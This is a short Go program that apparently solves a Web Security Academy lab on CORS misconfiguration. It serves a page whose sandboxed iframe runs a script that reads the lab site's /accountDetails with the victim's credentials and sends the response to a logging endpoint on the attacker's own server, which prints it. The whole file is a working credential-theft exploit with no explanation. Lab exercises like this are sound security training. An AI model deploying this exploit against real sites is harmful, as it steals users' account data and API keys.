package main

import (
	"fmt"
	"log"
	"net/http"
	"net/url"
	"os"
)

func main() {
	payload := `
<!DOCTYPE html>
<html>
<head></head>
<body>
	<iframe sandbox="allow-scripts allow-top-navigation allow-forms" srcdoc="<script>
    var req = new XMLHttpRequest();
    req.onload = reqListener;
    req.open('get','https://0a17008004603a6e81de3ebf00c5008d.web-security-academy.net/accountDetails',true);
    req.withCredentials = true;
    req.send();
    function reqListener() {
        location='http://localhost:7777/log?key='+encodeURIComponent(this.responseText);
    };
	</script>"></iframe>
</body>
</html>`

	http.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) {
		fmt.Fprint(w, payload)
	})

	http.HandleFunc("/log", func(w http.ResponseWriter, r *http.Request) {
		un, _ := url.QueryUnescape(r.URL.String())
		fmt.Fprintf(os.Stdout, "LOG=%s\n", un)
	})

	log.Println("Listening on http://localhost:7777")
	log.Fatal(http.ListenAndServe(":7777", nil))
}
